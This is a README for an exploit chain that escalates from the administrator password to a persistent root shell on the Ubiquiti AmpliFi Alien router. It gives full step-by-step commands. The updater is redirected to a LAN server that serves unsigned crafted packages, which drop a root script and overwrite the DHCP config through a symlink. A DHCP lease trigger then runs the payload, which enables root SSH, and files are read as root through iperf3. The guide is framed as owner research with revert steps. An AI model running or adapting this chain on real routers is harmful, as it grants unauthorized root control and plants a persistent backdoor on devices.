# AmpliFi Alien (`AFi-ALN-R`) root access without UART

A local privilege escalation from the administrator password to a root shell on
the AmpliFi Alien Router `AFi-ALN-R` running stock firmware `4.0.8`.

**Status:** tested once on a real `AFi-ALN-R` with stock `4.0.8` on 2026-12-16.
No UART, recovery mode, reboot or NAND write is needed.

> **Use only on hardware you own.** This is for research and interoperability.
> It is not remote: you need LAN access to the router and the administrator
> password. It is not tested on `4.0.6` or any other model or firmware version.
> Ubiquiti may fix this in a later update. See the disclaimer at the end.

## Compatibility and prerequisites

- **Model:** Ubiquiti AmpliFi Alien Router `AFi-ALN-R` only.
- **Firmware:** stock `4.0.8` only (the chain was verified on that version).
- **Access:** the PC must be on the router LAN. You need the router
  administrator password (the one used for the web UI / mobile app).
- **PC tools:** Python 3, OpenSSL (`openssl` in `PATH`), `iperf3` (for the
  read-back helper), and `paramiko` for the SSH helper scripts:
  `python3 -m pip install paramiko`.
- Put the PC and router IPs in environment variables so you do not have to
  repeat them:

```bash
export ROUTER_IP=<ROUTER_IP>      # the router's LAN IP
export PC_IP=<PC_IP>              # the PC's LAN IP, reachable by the router
export SRP9016_PASSWORD='<ADMIN_PASSWORD>'
export ROUTER_PASSWORD="$SRP9016_PASSWORD"
export ADMIN_PASSWORD="$SRP9016_PASSWORD"
```

None of the scripts contains an IP address or a password. If a password
variable is unset, the script prompts for it.

## How the chain works

1. The admin service on TLS port `9016` (SRP, `caps=1` SecretStream) exposes
   `FwUpdate.SetFwUpdateConfig`. An authenticated admin can change the update
   URL and channel used by `fwupdated` (which runs as root), pointing it at a
   server on the LAN.
2. `fwupdated` downloads and runs a `filterdns` package without an RSA
   signature check against the package itself.
3. **Run A:** a crafted `filterdns` package passes the updater's SHA-256 check
   and extracts a root-owned script to `/tmp/dns-filter-db/tools/evil.sh`.
4. **Run B:** a second package contains the symlink
   `package.plain -> /etc/config/dhcp`. When the updater decrypts into
   `package.plain`, it follows the symlink and overwrites `/etc/config/dhcp`
   with a copy that adds `option leasetrigger '/tmp/dns-filter-db/tools/evil.sh'`
   to `config odhcpd 'odhcpd'`.
5. `odhcpd` is reloaded and a DHCP request triggers the lease trigger as root.
6. The payload writes the `SSH` flag to the `prst` partition (`misc` section)
   and starts `dropbear` on port 22. The `ubnt` account has UID 0 and uses the
   administrator password.

## Step-by-step

All commands run from the repository root.

### 0. Download the router's original `/etc/config/dhcp`

Before becoming root, the router can read files through `Device.RunIperf`
(iperf3 runs as root). This helper starts the router-side iperf3 server and
pulls the file back with a local iperf3 client:

```bash
chmod +x scripts/reverse_read.sh
./scripts/reverse_read.sh "$ROUTER_IP" /etc/config/dhcp ./dhcp.orig
```

Check that the file starts with `config dnsmasq` and contains
`config odhcpd 'odhcpd'`. Keep `dhcp.orig`: it is your rollback copy for
`/etc/config/dhcp`. **Do not publish it** — it contains your LAN hosts, IPs
and MAC addresses.

Alternative: read the same file later via `scripts/reverse_read.sh` after each
step to verify what the router actually sees.

### 1. Check the port-9016 session

```bash
python3 scripts/alien_rpc.py --call FwUpdate GetFwUpdateConfig '{}'
```

Default values are `url=https://www.ubnt.com/update/amplifi/check/` and
`channel=stable`. The script uses `ROUTER_IP` and `SRP9016_PASSWORD` (or
prompts).

### 2. Build both packages

```bash
python3 scripts/make_pkgs.py \
  --dhcp-base ./dhcp.orig \
  --version-a 9.9.9 \
  --version-b 9.9.10
```

This writes `build/pkgA.bin` (Run A) and `build/pkgB.bin` (Run B). The versions
must be different from the router's local `dns-filter-db` version (`dfv` sent
in the update query; stock was `1.0.7` in the tested unit) and different from
each other. If the update does not trigger, check the HTTP request log on the
PC for `dfv=` and pick another version.

`make_pkgs.py` uses the AES-256-CBC key derived from the stock
`dns-filter-db-lib.sh` obfuscation (`-iter 6144`). Use `--lib-sh` to extract
the key from your own copy of that firmware file, or `--key` to override it.

### 3. Serve the packages from the PC

```bash
cp build/pkgA.bin www/pkgA.bin
python3 scripts/render_www.py --version 9.9.9 --pkg-name pkgA.bin
python3 -m http.server 18080 --bind 0.0.0.0 --directory www
```

`render_www.py` writes `www/check/index.html` using `PC_IP` (or `--pc-ip`) and
port `18080` (or `--port`). Check from the PC that
`http://<PC_IP>:18080/check/` returns the JSON and
`http://<PC_IP>:18080/pkgA.bin` returns the package.

### 4. Point `fwupdate` at the PC and run A

Send the object **unwrapped** (do not nest it under `{"config": {...}}`):

```bash
TS=$(python3 -c "import time;print(int(time.time()*1000000))")
python3 scripts/alien_rpc.py \
  --call FwUpdate SetFwUpdateConfig \
    "{\"distributed_config\":{\"LastUpdateTimestamp\":\"$TS\"},\"fw_update_config\":{\"url\":\"http://<PC_IP>:18080/check/\",\"channel\":\"beta\"}}" \
  --call FwUpdate GetFwUpdateConfig '{}'
python3 scripts/alien_rpc.py --timeout 45 --call FwUpdate CheckForFwUpdate '{}'
```

Expected: `SetFwUpdateConfig` returns `{"changed": true}` and
`GetFwUpdateConfig` shows the new URL/channel. `CheckForFwUpdate` returns
`null` and asks `fwupdated` to check immediately. Wait a few seconds.

Verify that the script was extracted (without opening SSH):

```bash
./scripts/reverse_read.sh "$ROUTER_IP" /tmp/dns-filter-db/tools/evil.sh ./evilA.sh
sha256sum ./evilA.sh scripts/payload.sh
```

Both hashes must match.

### 5. Run B: install the modified `/etc/config/dhcp`

```bash
cp build/pkgB.bin www/pkgB.bin
python3 scripts/render_www.py --version 9.9.10 --pkg-name pkgB.bin
python3 scripts/alien_rpc.py --timeout 45 --call FwUpdate CheckForFwUpdate '{}'
```

Wait a few seconds. Verify the read-back contains the trigger:

```bash
./scripts/reverse_read.sh "$ROUTER_IP" /etc/config/dhcp ./dhcp_afterb.txt
grep -n leasetrigger ./dhcp_afterb.txt
```

Expected: `option leasetrigger '/tmp/dns-filter-db/tools/evil.sh'`.
The updater can print an error **after** overwriting the file because the
symlink is removed before `package.plain` is extracted; that is normal if the
read-back shows the new `leasetrigger`.

### 6. Reload `odhcpd` and trigger the lease trigger

```bash
python3 scripts/web_client.py --host "$ROUTER_IP" restart-dhcp
python3 scripts/trigger_dhcp.py --router-ip "$ROUTER_IP" --pc-ip "$PC_IP"
```

`restart-dhcp` logs in to the web UI (`beta.php` with `do=restart_dhcp`).
`trigger_dhcp.py` sends a `DHCPREQUEST` from a socket bound to the PC LAN IP to
the router on UDP 67 (and to broadcast). A plain `DHCPDISCOVER` did not trigger
the lease script in testing; the `DHCPREQUEST` did.

Check that port 22 is open after about 2 seconds. Verify the payload markers
without SSH:

```bash
./scripts/reverse_read.sh "$ROUTER_IP" /tmp/root-ran ./root-ran.txt
./scripts/reverse_read.sh "$ROUTER_IP" /tmp/root-done ./root-done.txt
cat ./root-ran.txt ./root-done.txt
```

Expected: `uid=0` and `misc=SSH`.

### 7. Use the root shell

```bash
python3 scripts/ssh_exec.py --host "$ROUTER_IP" 'id; uname -a; /usr/bin/prst_tool -r misc'
# uid=0(ubnt) gid=0(ubnt)
# misc=SSH
```

You can also use a normal SSH client: user `ubnt`, password = the router admin
password. `ubnt` has UID 0; the `root` account in `/etc/shadow` stays locked.

Optional after root: `scripts/backup_router2.py --out ./backup` saves raw flash
dumps. Keep that directory private and never commit it. `scripts/snapshot_cfg.py`
reads `cfg`/`cfg2` and writes cleaned copies without the test `fwupdate` URL or
`leasetrigger` artifact.

## Revert the changes

1. **Reset the `fwupdate` config** to factory values over port 9016:

```bash
TS=$(python3 -c "import time;print(int(time.time()*1000000))")
python3 scripts/alien_rpc.py \
  --call FwUpdate SetFwUpdateConfig \
    "{\"distributed_config\":{\"LastUpdateTimestamp\":\"$TS\"},\"fw_update_config\":{\"url\":\"https://www.ubnt.com/update/amplifi/check/\",\"channel\":\"stable\"}}"
python3 scripts/alien_rpc.py --call FwUpdate GetFwUpdateConfig '{}'
```

This removes the test URL and `beta` channel from `etc/config/fwupdate` in the
UBI `cfg` volume.

2. **Restore `/etc/config/dhcp`.** It lives in RAM (`/tmp/persist`) and is not
   stored in `cfg`, so a reboot also clears the modified copy. Without reboot,
   copy your saved `dhcp.orig` over `/tmp/persist/etc/config/dhcp` (for example
   with `scripts/ssh_exec.py`) and reload `odhcpd` with
   `python3 scripts/web_client.py --host "$ROUTER_IP" restart-dhcp` or
   `/etc/init.d/odhcpd restart`.

3. **Remove temporary files:** `rm -rf /tmp/dns-filter-db /tmp/dns-filter-db.* /tmp/dns-filter-db.package /tmp/root-ran /tmp/root-done`. They are in RAM and also disappear on reboot.

4. **Remove the persistent SSH flag and stop `dropbear`:**

```bash
python3 scripts/ssh_exec.py --host "$ROUTER_IP" '/etc/init.d/dropbear stop; /usr/bin/prst_tool -e misc'
```

Keep in mind that clearing `SSH` from `prst/misc` also disables SSH in the
factory recovery system. Delete `/tmp/root-*` now. After a reboot, confirm that
port 22 is closed.

## Risks and side effects

- **Persistent root SSH:** the `SSH` flag is stored in the `prst` MTD partition
  (`misc` section) and survives reboots. While it is set, `dropbear` listens on
  port 22 and any LAN client that knows the administrator password can log in
  as UID 0. Remove the flag when you are done.
- **Warranty and support:** sending the router to support with these changes or
  with SSH enabled may void the warranty or complicate diagnosis. Reset the
  router to stock before any RMA if possible.
- **Configuration changes:** `fwupdate` URL/channel are persisted in `cfg`.
  `Run B` replaces `/etc/config/dhcp` with a modified copy; if the DHCP config
  is wrong, LAN clients can lose DHCP until you restore `dhcp.orig` or reboot.
- **Vendor fixes:** Ubiquiti can fix the unsigned package/URL issue in a later
  firmware update. Do not assume this works on future versions.
- **No remote exploit:** this requires the admin password and LAN access. It is
  not a remote unauthenticated attack.

## Out of scope

Installing OpenWrt or writing to NAND/kernel/rootfs is not part of this
repository; that work is still in progress.

## Disclaimer

This software and documentation are provided "as is", without warranty of any
kind. Use it only on hardware you own, at your own risk. The authors are not
responsible for damage, data loss, bricked devices, or warranty issues. Follow
the license terms below.

## License

MIT — see [LICENSE](LICENSE).
